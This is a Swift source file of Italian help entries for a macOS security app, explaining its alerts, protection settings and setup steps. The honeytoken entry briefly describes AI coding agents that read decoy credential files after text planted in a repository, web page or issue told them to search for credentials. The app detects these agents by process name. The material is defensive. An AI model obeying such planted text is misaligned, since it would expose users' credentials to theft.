                """
            ),
            LocalizedEntry(
                id: "alert_network_settings_changed",
                title: "🌐 Le impostazioni di rete sono diverse da prima",
                summary: "I server DNS, il router o la configurazione automatica del proxy (PAC) distribuiti dalla rete connessa sono diversi da quanto la stessa rete aveva dato in precedenza. È possibile un server DHCP falso o un attacco man-in-the-middle tramite WPAD.",
                details: """
                • Cosa mostra la notifica: il nome della rete e il server DNS, il router o l'host PAC mai visto prima, oppure che WPAD è stato attivato.
                • Un server DNS aggiunto alle impostazioni salvate di un servizio (mostrato con il nome del servizio): è stato scritto da `networksetup -setdnsservers` o dal pannello Rete, da te, da un amministratore o da un programma, e non si può sapere quale. Se non sei stato tu, ripristina i server DNS in Impostazioni di Sistema > Rete.
                • Cause innocue: un router sostituito, un cambio di provider o di impostazioni; un amministratore che ha cambiato le impostazioni di una rete aziendale o scolastica.
                • Risposta automatica: solo notifica. Nessuna impostazione viene cambiata e nessun traffico bloccato. La stessa notifica viene inviata una sola volta.
                """,
                recommendation: """
                1. Se sa di aver cambiato router o provider, accetti con «Aggiorna il riferimento delle impostazioni di rete allo stato attuale…».
                2. In caso contrario, smetta di usare quella rete e passi a una connessione affidabile, come quella mobile.
                3. Se WPAD è stato attivato, disattivi il «rilevamento automatico del proxy» in Impostazioni di Sistema > Rete > la connessione in uso > Dettagli > Proxy.
                """
            ),
            LocalizedEntry(
                id: "alert_docker_risk",
                title: "⚠️ Rilevata configurazione di container Docker rischiosa",
                summary: "Ti avvisa che è appena stato avviato un container con `--privileged` oppure con `docker.sock` montato.",
                details: """
                • Causa: i container privilegiati e i mount del socket Docker permettono a un container di controllare l'host, creando un rischio di escape dal container.
                • Difesa automatica: nessuna (solo notifica).
                """,
                recommendation: """
                1. Se è intenzionale (ad esempio un agente di monitoraggio), non è necessaria alcuna azione.
                2. In caso contrario, verifica il container con `docker ps` e `docker inspect` e fermalo.
                """
            ),
            LocalizedEntry(
                id: "alert_critical_file_tampering",
                title: "🚨 Rilevata manomissione di un file di sistema critico",
                summary: "Appare quando viene rilevata una modifica, un'eliminazione o un nuovo file tra file critici come sudoers, la configurazione SSH, PAM, hosts, o l'authorized_keys di root.",
                details: """
                • Causa: una modifica di configurazione da parte di un amministratore (`sudo visudo`, modifica delle impostazioni SSH), una modifica effettuata da software, oppure un attaccante che eleva i privilegi o installa una backdoor.
                • Difesa automatica: solo notifica. Il nuovo stato non viene mai accettato automaticamente come legittimo.
                • Correlato: «Il rilevamento delle manomissioni dei file critici non funziona» significa che le scansioni sono fallite ripetutamente perché non è stato possibile contattare l'helper privilegiato.
                • Indizio SSH: la notifica aggiunge le sessioni SSH aperte nello stesso periodo (da 30 minuti prima della modifica): sorgente, account, metodo di autenticazione e se la sessione è ancora aperta. È solo un indizio basato sulla sovrapposizione degli orari e non indica se quella sessione ha modificato il file (questo Mac non registra quale processo ha scritto). Se non è stato trovato alcun accesso SSH, lo segnala.
                """,
                recommendation: """
                1. Verifica se tu o un amministratore avete modificato i file mostrati nella notifica.
                2. In caso contrario, cerca voci `NOPASSWD` in `/etc/sudoers`, chiavi sconosciute in `authorized_keys` e simili, e rimuovile.
                3. Cambia la password amministratore ed esegui l'audit di sicurezza.
                """
            ),
            LocalizedEntry(
                id: "alert_log_audit_anomaly",
                title: "🔔 Audit dei log: rilevate righe di un tipo noto",
                summary: "Inviata dal controllo periodico dei log quando trova righe di cui tipo e azione sono chiari, come errori di autenticazione e modifiche ai permessi. Il titolo mostra il tipo e il numero.",
                details: """
                • Causa: scritta per tipo nella riga «Causa» della notifica (ad esempio una password sudo errata, un accesso SSH rifiutato o un blocco di Gatekeeper).
                • Contenuto: la conclusione, cosa fare, la causa, il programma e la sua firma, la prima comparsa, la frequenza passata di quel tipo e il comando di verifica. La gravità è fissa per tipo.
                • Difesa automatica: nessuna (solo notifica).
                """,
                recommendation: """
                1. Se era una tua azione (il tuo sudo, il tuo errore di accesso), non serve alcuna azione.
                2. Se non la riconosci, segui l'azione indicata dalla notifica e guarda le righe con il suo comando di verifica.
                3. In caso di dubbio, usa «Copia materiali per consulenza IA» per chiedere a un assistente IA.
                """
            ),
            LocalizedEntry(
                id: "alert_secret_in_clipboard",
                title: "🔑 Chiave riservata rilevata negli appunti",
                summary: "Ti informa che una chiave API o una chiave privata (OpenAI, Anthropic, GitHub, AWS, ecc.) si trova negli appunti.",
                details: """
                • Causa: hai copiato una chiave API, un token o una chiave privata.
                • Difesa automatica: solo notifica (gli appunti non vengono svuotati).
                """,
                recommendation: """
                1. Fai attenzione a non incollarla per errore in un sito web o in una chat IA.
                2. Al termine, copia un altro testo per sovrascriverla.
                3. Se l'hai condivisa per errore, revocala e rinnovala subito nella console del servizio.
                """
            ),
            LocalizedEntry(
                id: "alert_honeytoken_access",
                title: "🍯 Rilevato accesso all'honeytoken delle credenziali",
                summary: "Segnala che è stato letto un file di credenziali esca posizionato da RoamSwitch (ad esempio ~/.aws/credentials).",
                details: """
                • Cosa mostra la notifica: il percorso del file esca, il programma che ha effettuato l'accesso (percorso e PID), il suo processo padre e il comando (segreti mascherati).
                • Quando chi ha effettuato l'accesso non è identificabile: la notifica lo dice e mostra cosa è stato controllato (i processi con il file aperto, la registrazione delle esecuzioni dei processi). Il processo che ha letto spesso è già terminato; se la registrazione delle esecuzioni è attiva, vengono elencati i comandi avviati nello stesso momento (non necessariamente hanno letto il file). Se «Registrazione dei processi che aprono file» è attiva (finestra «Registro di esecuzione dei processi»), viene indicato il processo che ha letto, con PID, padre, comando e firma, e le ipotesi vengono omesse; se è disattivata, in pausa per carico o non ancora avviata, la notifica lo dice.
                • Difesa automatica: solo notifica e registrazione (viene aggiunta un'esca correlata; la rete non viene interrotta).
                • Quando l'ha letto un agente IA: se il processo che legge o uno dei suoi antenati (fino a otto livelli sopra) è un agente di programmazione IA (claude, codex, gemini, opencode, aider, goose, cursor-agent, openclaw, qwen, crush), l'avviso indica l'agente e il suo PID. Di solito la causa è un testo in un repository, una pagina o una issue letti dall'agente che gli chiedeva di cercare credenziali. L'avviso invita a controllare le istruzioni date all'agente e ciò che gli è stato fatto leggere.
                """,
                recommendation: """
                1. Guardi il percorso e il comando di chi ha effettuato l'accesso e verifichi se l'ha eseguito lei stesso.
                2. Se non lo riconosce, controlli posizione e firma del programma, lo fermi e revochi e riemetta le credenziali coinvolte (chiavi AWS, chiavi SSH, autenticazione Docker e così via).
                3. Se chi ha effettuato l'accesso è sconosciuto, attivi la registrazione delle esecuzioni dei processi; da allora la notifica elencherà i comandi avviati nello stesso momento (feat_exec_recorder). Per far indicare il processo che ha letto, attivi anche nella stessa finestra «Registrazione dei processi che aprono file».
                """
            ),
            LocalizedEntry(
                id: "alert_airgap_failed",
                title: "🚨 Interruzione automatica della rete non riuscita",
                summary: "Un avviso urgente che appare quando è stata tentata un'interruzione di emergenza (ransomware, spoofing ARP, rilevamento XProtect, ClickFix, ecc.) ma non è stato possibile applicare il blocco completo di pf.",
                details: """
                • Causa: l'helper privilegiato non ha risposto (non approvato, arrestato, o timeout scaduto). Appare dopo 3 tentativi falliti.
                • Se l'helper non risponde affatto, il titolo è «Interruzione automatica della rete non confermata».
                • Stato attuale: il traffico in entrata potrebbe essere bloccato dal firewall applicativo, ma il traffico in uscita non è stato fermato.
                """,
                recommendation: """
                1. Disattiva subito il Wi-Fi oppure scollega il cavo di rete.
                2. Gestisci la minaccia (chiudi i processi, esegui scansioni).
                3. Verifica poi lo stato dell'helper (faq_helper_troubleshooting).
                """
            ),
        ]
    }

    // MARK: - Settings

    private static func settingsIt() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "set_trusted_networks",
                title: "Reti registrate e livelli di protezione per rete",
                summary: "Registra la rete attuale come Casa, Lavoro, Tethering, ecc., e imposta il livello di protezione di ogni rete (Attendibile / Protezione standard / Blocco massimo).",
                details: """
                • Registra: Registra rete attuale → Registra come «Casa» (Attendibile) / Registra come «Lavoro» (livello di protezione della rete: protezione standard) / Registra come «Tethering» (livello di protezione della rete: protezione standard) / Registra con nome personalizzato…. Le reti vengono identificate dall'indirizzo MAC del gateway.
                • Cambia livello: scegli la rete sotto «Rete attuale: …» oppure «Reti registrate (n)» e scegli 🟢 / 🟡 / 🔴.
                • Rinomina o rimuovi: Rinomina…, Annulla registrazione, oppure Elimina.
                """,
                recommendation: "Casa come 🟢 Attendibile e Lavoro o Tethering come 🟡 Protezione standard funzionano bene. È più sicuro lasciare non registrato un Wi-Fi da ufficio condiviso, mantenendolo sotto Blocco massimo."
            ),
            LocalizedEntry(
                id: "set_away_default_level",
                title: "Protezione predefinita fuori sede (livello per le reti non registrate)",
                summary: "Sceglie il livello di protezione applicato automaticamente quando ti unisci a una rete che non hai registrato. Inizialmente 🔴 Blocco massimo.",
                details: """
                • Impostazione: «Protezione predefinita fuori sede: …» nel menu, poi 🟢 Attendibile / 🟡 Protezione standard / 🔴 Blocco massimo.
                • Influisce anche sulle funzioni condizionate dall'essere su una rete non attendibile, come la Protezione dalle minacce DNS (solo fuori sede), la connessione automatica VPN, il blocco ARP/NDP del gateway, e lo spegnimento automatico del Bluetooth.
                """,
                recommendation: "Se non usi servizi di condivisione o AirDrop fuori sede, è vivamente consigliato lasciarlo su Blocco massimo."
            ),
            LocalizedEntry(
                id: "set_manual_override",
                title: "Override manuale e protezione dal dimenticare di ripristinare",
                summary: "Imposta temporaneamente a mano un livello di protezione per una durata scelta. Torna al rilevamento automatico allo scadere del tempo o al cambio di rete, così non dimentichi di ripristinare la protezione.",
                details: """
                • Impostazione: Override manuale → un livello (🟢 / 🟡 / 🔴) → una durata.
                • Durate: Fino alla disconnessione (Consigliato), Per 1 ora, Per 4 ore, Fino all'annullamento manuale.
                • Annulla: Override manuale → Torna al rilevamento automatico, oppure «🔄 Rimuovi override manuale (Auto)» in alto nel menu.
                • Rilasciare un contenimento Air-Gap annulla anche qualsiasi override manuale.
                """,
                recommendation: "Quando allenti temporaneamente la protezione per una presentazione o un lavoro di sviluppo, usa Fino alla disconnessione o Per 1 ora così da non restare mai senza protezione fuori sede."
            ),
            LocalizedEntry(
                id: "set_pro_default_guards",
                title: "Protezioni attivate automaticamente con Pro, e protezioni opzionali",
                summary: "Alla prima attivazione di una licenza Pro, le protezioni di difesa autonoma che per lo più si limitano a notificare, danno pochi falsi allarmi e non richiedono permessi o configurazioni aggiuntivi vengono attivate automaticamente. Ciò che potrebbe ostacolare l'uso normale, o che richiede permessi, configurazioni o comunicazioni esterne aggiuntivi, resta facoltativo. In seguito, viene rispettata la scelta di attivazione/disattivazione che fai per ogni protezione.",
                details: """
                • Attivate automaticamente (una volta, alla prima attivazione di Pro): blocco automatico delle porte di ascolto sconosciute, rilevamento delle scansioni delle porte in entrata (compreso il blocco automatico di 10 minuti della sorgente della scansione), rilevamento della forza bruta SSH (attivo solo con l'accesso remoto attivo), rilevamento ransomware tramite file esca e tramite entropia, honeytoken delle credenziali, blocco automatico al rilevamento di spoofing ARP, disconnessione di rete automatica al rilevamento di malware da XProtect, controllo periodico dei log, monitoraggio delle manomissioni dei file di sistema critici, monitoraggio delle manomissioni dei lockfile delle dipendenze, rilevamento di reverse shell e monitoraggio delle modifiche alle impostazioni di rete. Quando vengono attivate le interruzioni ARP e XProtect, appare un avviso unico che lo spiega.
                • Attive per impostazione predefinita con Pro: Protezione Web ed e-mail, monitoraggio delle registrazioni di avvio automatico (LaunchAgent/Daemon), Protezione dalle minacce DNS (applicata solo nelle reti fuori casa) e Protezione link (blocco automatico dei siti palesemente fraudolenti).
                • Disattivate per impostazione predefinita (opzionali): blocco automatico ClickFix, rilevamento rischi Docker, protezione fisica della porta BadUSB, blocco automatico dell'archiviazione USB, blocco ARP/NDP del gateway, spegnimento automatico Bluetooth, registro di esecuzione dei processi, monitoraggio dell'accesso alle credenziali del browser, tunnel VPN, abbinamento del Sensor, verifica attiva delle vulnerabilità e verifica delle firme npm. Ciascuna può interrompere l'uso normale (interruzione della rete, dispositivi di input, unità esterne, audio), richiede un permesso o un'installazione aggiuntivi (Accesso completo al disco, Accessibilità, blueutil), richiede impostazioni personali come una lista di elementi consentiti, oppure contatta un server esterno. Il provider della Protezione dalle minacce DNS è una tua scelta.
                • Attiva per impostazione predefinita anche nell'edizione gratuita: protezione degli appunti (chiavi API e comandi ClickFix).
                • Le protezioni aggiunte nelle versioni successive ricevono il proprio valore predefinito, una sola volta, per gli utenti Pro esistenti. Una protezione che disattivi resta disattivata anche se la licenza viene riattivata. Se la licenza viene rimossa, le protezioni esclusive Pro vengono disattivate, e quelle che erano attive tornano attive per impostazione predefinita alla successiva attivazione di Pro.
                • Segni nel menu: ✅ significa che l’impostazione è attiva e la protezione funziona. 🟡 significa che funziona solo in parte (helper non connesso, estensione di sistema in attesa di approvazione, file illeggibili). ⚠️ significa che l’impostazione è attiva ma la protezione non funziona (Pro non attivo, helper non connesso, input illeggibile, niente da sorvegliare, nessuna esca posizionata). Il motivo compare tra parentesi quadre in fondo alla voce e nel suggerimento. Lo stesso stato è liveState e liveStateReason in `get_guard_status`.
                • Quando la licenza non può essere verificata all’avvio: se la licenza salvata non risulta valida (Pro scaduto, emesso per un altro Mac, firma non valida), poco dopo l’avvio una notifica nomina le protezioni ancora attive ma ferme. Subito dopo la prima attivazione di Pro, una notifica indica anche cosa si è attivato, cosa attivi tu e cosa ancora non funziona (approvazione dell’helper, dell’estensione di sistema, accesso completo al disco, registrazione delle cartelle da sorvegliare).
                • Auto-monitoraggio (riavvio dopo un arresto anomalo): disattivato per impostazione predefinita. Se accetti nella voce di menu «Auto-monitoraggio…», il piccolo programma di controllo incluso nell’app viene registrato come elemento login (potrebbe servire l’approvazione in Impostazioni di Sistema). Il suo stato compare nel menu e in `get_detection_coverage` (liveState e liveStateReason di T1685). Si disattiva dalla stessa voce e la disinstallazione lo rimuove. Una volta attivato, il programma di controllo si avvia subito. Se serve l’approvazione in Impostazioni di Sistema, funziona dopo l’approvazione.
                • Quando le notifiche di macOS non sono consentite, o lo stile è «Nessuno», gli avvisi non compaiono sullo schermo (restano nella cronologia notifiche). In cima al menu compare la riga «Le notifiche non sono consentite…» e nelle finestre di diagnosi e cronologia notifiche compare un banner. La guida del primo avvio ha anche una pagina sulle notifiche e sui permessi necessari in seguito (accesso completo al disco, estensione di sistema, accessibilità, servizi di localizzazione).
                """,
                recommendation: "Dopo aver attivato Pro, controlla i segni di spunta ✅ nel menu. Lascia disattivate le protezioni che non si adattano al tuo uso (ad esempio Docker se non lo usi), e attiva ciò di cui hai bisogno (ad esempio la VPN se usi spesso il Wi-Fi pubblico)."
            ),
            LocalizedEntry(
                id: "set_usb_whitelist",
                title: "Impostazioni protezione USB / BadUSB (lista consentiti tastiere e permessi di archiviazione) (Pro)",
                summary: "Gestisci tastiere attendibili e dispositivi di archiviazione USB di lavoro in liste consentiti, e imposta il permesso di archiviazione su «Sola lettura» o «Lettura e scrittura».",
                details: """
                • Apri: «Monitoraggio porte e dispositivi» → «Impostazioni protezione USB / BadUSB…».
                • Tastiere: vengono aggiunte quando scegli «Fidati e consenti» nella finestra di approvazione; possono essere rimosse qui.
                • Archiviazione: viene aggiunta quando scegli «Consenti lettura-scrittura» oppure «Consenti in sola lettura» nella finestra di dialogo di connessione; qui puoi cambiare il permesso o rimuoverla. Se modifichi un dispositivo non collegato, scollegalo e ricollegalo perché la modifica venga applicata.
                • La scansione ClamAV alla connessione viene eseguita anche per i dispositivi consentiti. Viene eseguita in background e nel frattempo il dispositivo resta utilizzabile.
                """,
                recommendation: "Sui Mac che gestiscono dati sensibili, registrare l'archiviazione come Sola lettura riduce notevolmente il rischio di fughe di dati."
            ),
            LocalizedEntry(
                id: "set_watched_folders",
                title: "Cartelle monitorate dalla Protezione Web ed e-mail (Pro)",
                summary: "Aggiungi, rimuovi o ripristina le cartelle monitorate dalla protezione dei download (sorveglianza FSEvents e scansioni automatiche).",
                details: """
                • Cartelle predefinite: `~/Downloads`, `~/Desktop`, `~/Documents`, e la cartella di download di Mail.
                • Modifica: «Protezione Web ed e-mail (Scansione automatica download) (Pro)» → «📁 Cartelle monitorate» → «⚙️ Gestisci cartelle monitorate…».
                • Ripristina: «🔄 Ripristina predefiniti».
                • La cronologia recente delle scansioni (fino a 5 mostrate) e «Cancella cronologia scansioni» si trovano nello stesso menu.
                """,
                recommendation: "Se hai cambiato dove il tuo browser o le tue app di chat salvano i file, assicurati di aggiungere quella cartella."
            ),
            LocalizedEntry(
                id: "set_dns_policy",
                title: "Provider e criterio della Protezione dalle minacce DNS (Pro)",
                summary: "Scegli il provider DNS sicuro che blocca i domini dannosi, e quando si applica (solo fuori sede / sempre).",
                details: """
                • Impostazione: «Protezione dalle minacce DNS (Blocca malware e C2) (Pro)» → «Provider DNS: …» e «⚙️ Criterio di applicazione».
                • Provider: Quad9 (Blocco automatico malware e C2) / Cloudflare Security (1.1.1.2) / AdGuard DNS (Blocca minacce e pubblicità) / CleanBrowsing (Filtro di sicurezza).
                • Criterio: «Solo su Wi-Fi non attendibile (Consigliato)» oppure «Sempre attivo su tutte le reti (comprese quelle attendibili)». Con l'opzione solo fuori sede, sulle reti attendibili vengono ripristinate le impostazioni DNS originali.
                • L'elemento di stato nel menu apre le impostazioni di rete così puoi confermare cosa viene applicato.
                """,
                recommendation: "Per la maggior parte delle persone, Quad9 con il criterio riservato a fuori sede è una buona scelta. Evita il criterio sempre attivo se hai bisogno di un DNS interno aziendale."
            ),
            LocalizedEntry(
                id: "set_link_guard_modes",
                title: "Modalità, aggiornamento automatico, estensione di sistema e consenso temporaneo della Protezione link (Pro)",
                summary: "Configura la modalità della Protezione link, l'aggiornamento automatico dell'elenco delle minacce, lo stato di approvazione dell'estensione di sistema, e come consentire i siti bloccati per errore.",
                details: """
                • Modalità: «Protezione link (rilevamento connessioni di phishing) (Pro)» → «Disattivata», «Chiedi prima (blocca senza risposta)», oppure «Blocca automaticamente i siti di phishing evidenti (consigliato)». La modalità Avviso funziona solo quando l'estensione di sistema è attiva.
                • Aggiornamento automatico: fai clic su «Aggiornamento automatico: attivo (solo ricezione)» per disattivarlo. Continua a funzionare con i dati inclusi e il rilevamento degli omografi. La versione dell'elenco e il numero di domini vengono mostrati nel menu.
                • Punto di applicazione: «Applicazione: estensione di sistema (compatibile DoH)», «Applicazione: ripiego su hosts», «Attivazione dell'estensione di sistema…», oppure un errore dell'estensione di sistema. Mentre l'approvazione è in sospeso, appare «Approva l'estensione di sistema (apri Impostazioni di Sistema)…».
                • Consenti/blocca: «Consenti una volta (5 min)» su una notifica di blocco e «Consenti» nel pannello di avviso consentono il sito ciascuno per 5 minuti, e il permesso termina in orario anche se l'app viene chiusa e riaperta. «Blocca» nel pannello di avviso viene ricordato.
                """,
                recommendation: "Approva l'estensione di sistema e usa il blocco automatico con l'aggiornamento automatico attivo per la protezione più efficace."
            ),
            LocalizedEntry(
                id: "set_vpn_backend",
                title: "Impostazioni backend del tunnel VPN (WireGuard / Tailscale) (Pro)",
                summary: "Scegli il backend del tunnel VPN, importa una configurazione WireGuard, seleziona un exit node Tailscale, e configura il kill switch.",
                details: """
                • Apri: «Monitoraggio porte e dispositivi» → «Tunnel VPN (anti-MITM su reti non attendibili) (Pro)» → «Backend».
                • WireGuard: «Importa config WireGuard (.conf)…» → «Connessione automatica su reti non attendibili». Inoltre «Connetti ora», «Disconnetti» e «Rimuovi config». Lo stato mostra ad esempio «🟢 Connesso (ultimo handshake N s fa)», e il kill switch è sempre attivo. Se manca `wireguard-tools`, appaiono istruzioni di installazione.
                • Tailscale: scegli un nodo sotto «Exit-Node» («(nessuno — protezione disattivata)» per disattivarlo). Inoltre «Aggiorna candidati» e «Aggiorna stato». «Kill-switch: attivo (HTTPS e DNS non vengono bloccati)» è opzionale e disattivato per impostazione predefinita. HTTPS (porta 443), DNS, DHCP, ping e l'UDP usato da Tailscale non vengono bloccati.
                • Esempi di righe di stato: «⚪️ Non connesso (scegli «Connetti ora»)», «🟡 Il nodo di uscita selezionato è offline».
                """,
                recommendation: "Se usi già Tailscale, scegli Tailscale; altrimenti la configurazione WireGuard del tuo provider VPN è l'opzione più semplice."
            ),
            LocalizedEntry(
                id: "set_language",
                title: "Lingua di visualizzazione (risposte dell'app e di MCP)",
                summary: "RoamSwitch può essere visualizzato in 10 lingue (日本語, English, 简体中文, 繁體中文, 한국어, Deutsch, Français, Español, Italiano, Português). Le risposte del server MCP e questa base di conoscenza usano la stessa lingua.",
                details: """
                • Impostazione: scegli nel menu sotto «Lingua / Language». «Segui impostazioni di sistema» usa la lingua preferita di macOS.
                • MCP: il server MCP legge la lingua scelta nell'app. Se segue il sistema e la lingua di sistema non è supportata, risponde in inglese.
                • Lo strumento `get_app_help` accetta un argomento `language` per scegliere la lingua di risposta a ogni chiamata. Le ricerche trovano corrispondenze di parole chiave in qualsiasi lingua.
                """,
                recommendation: "Per parlare con il tuo assistente IA in una lingua diversa da quella dell'app, usa l'argomento `language` di `get_app_help`."
            ),
        ]
    }

    // MARK: - Troubleshooting: setup

    private static func troubleshootingItSetup() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "faq_free_vs_pro",
                title: "Differenza tra l'edizione gratuita e la versione Pro a vita",
                summary: "L'edizione gratuita include, senza limiti di tempo, il cambio automatico della protezione in base alla rete, l'audit di sicurezza, e una serie di strumenti di verifica manuale. Pro sblocca il contenimento automatico, le difese in tempo reale e gli avvisi di pattugliamento.",
                details: """
                [Gratis]
                • Cambio automatico del filtro pacchetti PF a 3 livelli per rete, con connessioni in entrata di condivisione rifiutate e AirDrop arrestato, entrambi ripristinati automaticamente
                • Audit di sicurezza del Mac, stato di XProtect, e verifica sicurezza file/app
                • Elenchi delle porte esposte e dei dispositivi USB
                • Verifica sicurezza dei link, verifica manuale delle fughe di segreti/chiavi API, protezione degli appunti
                • Verifica CVE dei pacchetti, verifica attiva delle vulnerabilità, Audit registro di sicurezza Mac, cronologia notifiche
                • Scansioni manuali ClamAV e gestione della quarantena
                • Integrazione del server MCP
                [Pro a vita (acquisto unico 2.980 ¥ / 19,99 $, fino a 2 Mac)]
                • Rilevamento ransomware tramite file esca con Air-Gap, interruzione automatica collegata a XProtect, difesa ClickFix
                • Blocco automatico delle porte di ascolto sconosciute, isolamento dei server di sviluppo
                • Blocco automatico dello spoofing ARP, blocco ARP/NDP del gateway, tunnel VPN (WireGuard / Tailscale), avvisi di gemello malvagio
                • Protezione tastiera BadUSB, blocco automatico dell'archiviazione USB
                • Protezione Web ed e-mail (scansione automatica, quarantena, avvisi Pickle), Protezione dalle minacce DNS, Protezione link
                • Monitoraggio delle registrazioni di avvio automatico, rilevamento rischi Docker, monitoraggio manomissione file critici, controllo periodico dei log
                • Spegnimento automatico Bluetooth, notifiche di minaccia in tempo reale, avvisi di pattugliamento, aggiornamenti delle definizioni e scansioni pianificate, esportazione CSV dei log
                """,
                recommendation: "Scegli Pro se hai bisogno di contenimento automatico, difesa in tempo reale e monitoraggio in background."
            ),
            LocalizedEntry(
                id: "faq_homebrew_clamav",
                title: "Configurare ClamAV (scansione antivirus) e Homebrew",
                summary: "La scansione antivirus usa ClamAV, un software open source installabile con Homebrew. Senza di esso, l'integrazione con XProtect e tutte le funzioni proprie di RoamSwitch continuano a funzionare.",
                details: """
                • Homebrew: il gestore di pacchetti per macOS (https://brew.sh/).
                • Passaggi:
                  1. Esegui nel Terminale il comando ufficiale di installazione di Homebrew (indicato su https://brew.sh/).
                  2. Esegui `brew install clamav`. «📥 Installa ClamAV tramite Homebrew…» nel menu apre anche le istruzioni.
                  3. Scegli «🛡️ ClamAV (Antivirus gratuito)» → «🔄 Aggiorna database virus adesso».
                • Attivati da ClamAV: scansione rapida (Download/Scrivania), scansione cartella, scansioni nella Protezione Web ed e-mail e per l'archiviazione USB, e la scansione pianificata del pattugliamento.
                • Senza ClamAV: il filtraggio dei pacchetti, il monitoraggio delle porte, l'analisi dei link, la verifica della firma statica e altro continuano a funzionare.
                """,
                recommendation: "Installa Homebrew e ClamAV se vuoi che download e archiviazione USB vengano scansionati automaticamente."
            ),
            LocalizedEntry(
                id: "faq_blueutil_setup",
                title: "Spegnimento automatico del Bluetooth (Pro) e configurazione di blueutil",
                summary: "Disattivare automaticamente il Bluetooth fuori sede richiede lo strumento open source `blueutil`.",
                details: """
                • Contesto: macOS non offre un'API pubblica perché le app attivino/disattivino l'alimentazione del Bluetooth, quindi viene usato lo strumento a riga di comando `blueutil`.
                • Passaggi:
                  1. Esegui `brew install blueutil` nel Terminale (oppure usa «📥 Installa blueutil tramite Homebrew…» nel menu).
                  2. Attiva «Monitoraggio porte e dispositivi» → «Spegnimento automatico Bluetooth su reti non attendibili (Pro)».
                • Se non installato: nient'altro viene influenzato, e il menu mostra «🔵 Spegnimento automatico Bluetooth (non installato)».
                """,
                recommendation: "Per evitare il tracciamento radio e le vulnerabilità Bluetooth sul Wi-Fi pubblico, esegui `brew install blueutil` e attivala."
            ),
            LocalizedEntry(
                id: "faq_helper_troubleshooting",
                title: "Cosa fare quando appare «⚠️ Helper non connesso»",
                summary: "Passaggi di ripristino quando RoamSwitch non riesce a comunicare con lo strumento helper privilegiato (RoamSwitchHelper).",
                details: """
                1. Scegli «⚠️ Approva l'helper…» nel menu e segui i passaggi mostrati.
                2. Apri Impostazioni di Sistema → Generali → Elementi login ed estensioni e assicurati che RoamSwitchHelper sia attivo sotto Consenti in background.
                3. Assicurati che RoamSwitch sia nella cartella Applicazioni (faq_install_location).
                4. Premi «Riprova la registrazione del helper» nella finestra di benvenuto.
                5. Se continua a fallire, esegui `sudo killall RoamSwitchHelper` nel Terminale per riavviare l'helper (launchd lo rilancia automaticamente), poi riavvia RoamSwitch.
                """,
                recommendation: "Se l'helper smette di rispondere subito dopo un aggiornamento di macOS, controlla prima l'interruttore degli Elementi login, poi prova `sudo killall RoamSwitchHelper`."
            ),
            LocalizedEntry(
                id: "faq_install_location",
                title: "Posizione dell'app (avviata al di fuori della cartella Applicazioni)",
                summary: "macOS non registra l'helper privilegiato per un'app che si trova al di fuori della cartella Applicazioni, quindi RoamSwitch deve essere posizionato in `/Applications` o `~/Applications` e avviato da lì.",
                details: """
                • Posizioni che non consentono la registrazione: Download o Scrivania, esecuzione da un'immagine disco (.dmg) ancora montata, oppure quando Gatekeeper App Translocation ha spostato l'app in una posizione temporanea di sola lettura.
                • Guida: la procedura di benvenuto controlla la posizione all'avvio e propone «Sposta in Applicazioni e riavvia» oppure «Apri Applicazioni nel Finder».
                • Dopo lo spostamento: premi «Controlla di nuovo» oppure riavvia, poi approva l'helper.
                """,
                recommendation: "Trascina RoamSwitch dall'immagine disco nella cartella Applicazioni e avvialo da lì."
            ),
            LocalizedEntry(
                id: "faq_system_extension_approval",
                title: "Approvare l'estensione di sistema della Protezione link",
                summary: "Perché la Protezione link funzioni al meglio (compatibile DoH, modalità Avviso), l'estensione di sistema per il filtraggio dei contenuti deve essere approvata. Fino ad allora usa il ripiego su /etc/hosts.",
                details: """
                • Passaggi: «Protezione link (rilevamento connessioni di phishing) (Pro)» → «Approva l'estensione di sistema (apri Impostazioni di Sistema)…» → Impostazioni di Sistema → Generali → Elementi login ed estensioni, poi consenti l'estensione di rete di RoamSwitch.
                • Dopo l'approvazione: il menu mostra «Applicazione: estensione di sistema (compatibile DoH)».
                • Se appare un errore dell'estensione di sistema: assicurati che l'app sia nella cartella Applicazioni, poi riseleziona una modalità della Protezione link per riprovare.
                • Questo metodo non richiede revisione dell'App Store né richiesta di permessi aggiuntivi (firmata con Developer ID e notarizzata).
                • Se hai dimenticato di approvarla: dopo 10 minuti di attesa ricevi una notifica e la voce Protezione link nel menu mostra 🟡. Puoi aprire la schermata in qualsiasi momento da «Approva l’estensione di sistema (apri Impostazioni di Sistema)…» nel menu. Finché non è approvata agisce solo l’elenco di /etc/hosts.
                """,
                recommendation: "Approva l'estensione di sistema così la protezione resta valida anche quando il tuo browser usa DNS su HTTPS."
            ),
            LocalizedEntry(
                id: "faq_mcp_setup",
                title: "Configurare il server MCP (Claude Desktop, Claude Code e altri)",
                summary: "Come registrare il server MCP incluso in RoamSwitch con un client IA compatibile con MCP.",
                details: """
                • Percorso del binario: `/Applications/RoamSwitch.app/Contents/MacOS/RoamSwitchMCPServer`
                • Claude Desktop: aggiungi il percorso del binario come `command` sotto `mcpServers` in `~/Library/Application Support/Claude/claude_desktop_config.json`.
                • Claude Code: `claude mcp add roamswitch /Applications/RoamSwitch.app/Contents/MacOS/RoamSwitchMCPServer`
                • Altri client (Codex CLI e altri): https://roamswitch.com/mcp-setup.html
                • Lingua di risposta: segue l'impostazione «Lingua / Language» dell'app. `get_app_help` accetta un argomento `language` per chiamata.
                • La comunicazione con il server MCP avviene solo tramite stdio locale. Gli strumenti MCP che contattano un host esterno sono `run_npm_audit_signatures` (registro npm), solo Pro e opt-in, e `audit_url_safety` una volta attivati i suoi controlli di rete (richieste HEAD lungo i reindirizzamenti di un link e interrogazioni DNS per un indirizzo e-mail; disattivati per impostazione predefinita). `run_active_vuln_scan` sonda 127.0.0.1, e `get_exposed_ports` invia un HTTP GET a 127.0.0.1 per ogni porta esposta per leggerne le intestazioni. Gli strumenti di diagnosi possono inviare un ping ICMP al gateway predefinito della rete locale per ricavarne l'indirizzo MAC.
                """,
                recommendation: "Una volta registrato, chiedi alla tua IA qualcosa come «Verifica lo stato di sicurezza del mio Mac con RoamSwitch» e ti spiegherà i risultati dell'audit."
            ),
        ]
    }

    // MARK: - Troubleshooting: operation

    private static func troubleshootingItOperation() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "faq_network_cut_off",
                title: "Internet ha improvvisamente smesso di funzionare (contenimento Air-Gap / livello di protezione)",
